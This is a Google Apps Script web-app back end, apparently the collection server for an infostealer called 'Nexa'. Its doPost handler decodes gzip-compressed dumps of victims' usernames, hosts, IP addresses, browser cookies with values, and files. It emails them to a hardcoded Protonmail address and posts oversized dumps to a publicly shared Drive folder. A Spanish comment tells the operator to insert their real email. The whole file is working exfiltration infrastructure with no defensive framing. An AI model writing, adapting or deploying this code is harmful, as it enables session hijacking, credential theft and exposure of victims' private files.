const TO = "papus67@protonmail.com"; // <-- PON AQUÍ TU CORREO REAL

function out(s) {
  return ContentService.createTextOutput(String(s));
}

function getFolder() {
  const name = "Nexa_Dumps";
  const folders = DriveApp.getFoldersByName(name);
  return folders.hasNext() ? folders.next() : DriveApp.createFolder(name);
}

function doPost(e) {
  try {
    if (!e || !e.postData || !e.postData.contents) return out('error:no body');

    const body = JSON.parse(e.postData.contents);
    if (!body || !body.blob) return out('error:no blob');

    const jsonStr = Utilities.ungzip(
      Utilities.newBlob(Utilities.base64Decode(body.blob))
    ).getDataAsString();

    if (body.echo) return out('ECHO:' + jsonStr.slice(0, 600));

    const d = JSON.parse(jsonStr);
    const m = d.meta || {};
    const ck = d.cookies || [];
    const fl = d.files || [];

    const subject = `[Nexa] ${m.user || '?'}@${m.host || '?'} | ${ck.length} cookies | ${fl.length} files`;
    const head = [
      `user: ${m.user}`, `host: ${m.host}`, `ip: ${m.ip}`,
      `plat: ${m.platform}/${m.arch}`, `node: ${m.node}`,
      `tz: ${m.tz}`, `date: ${m.date}`,
      `cookies: ${ck.length}`, `files: ${fl.length}`
    ].join('\n');
    const top = ck.slice(0, 60)
      .map((c) => `${c.browser}/${c.profile} | ${c.host} | ${c.name} = ${c.value}`)
      .join('\n');
    const names = fl.map((f) => f.name).join('\n');
    const text = `${head}\n\n=== COOKIES ===\n${top}\n\n=== ARCHIVOS ===\n${names}`;

    const blob = Utilities.newBlob(jsonStr, 'application/json', `dump_${Date.now()}.json`);

    if (jsonStr.length > 18 * 1024 * 1024) {
      const f = getFolder().createFile(blob);
      f.setSharing(DriveApp.Access.ANYONE_WITH_LINK, DriveApp.Permission.VIEW);
      MailApp.sendEmail({ to: TO, subject, body: `${text}\n\nDUMP: ${f.getUrl()}` });
    } else {
      MailApp.sendEmail({ to: TO, subject, body: text, attachments: [blob] });
    }

    return out('ok');
  } catch (err) {
    try {
      MailApp.sendEmail({ to: TO, subject: '[Nexa] ERROR doPost', body: String((err && err.stack) || err) });
    } catch {}
    return out('error: ' + ((err && err.stack) || err));
  }
}
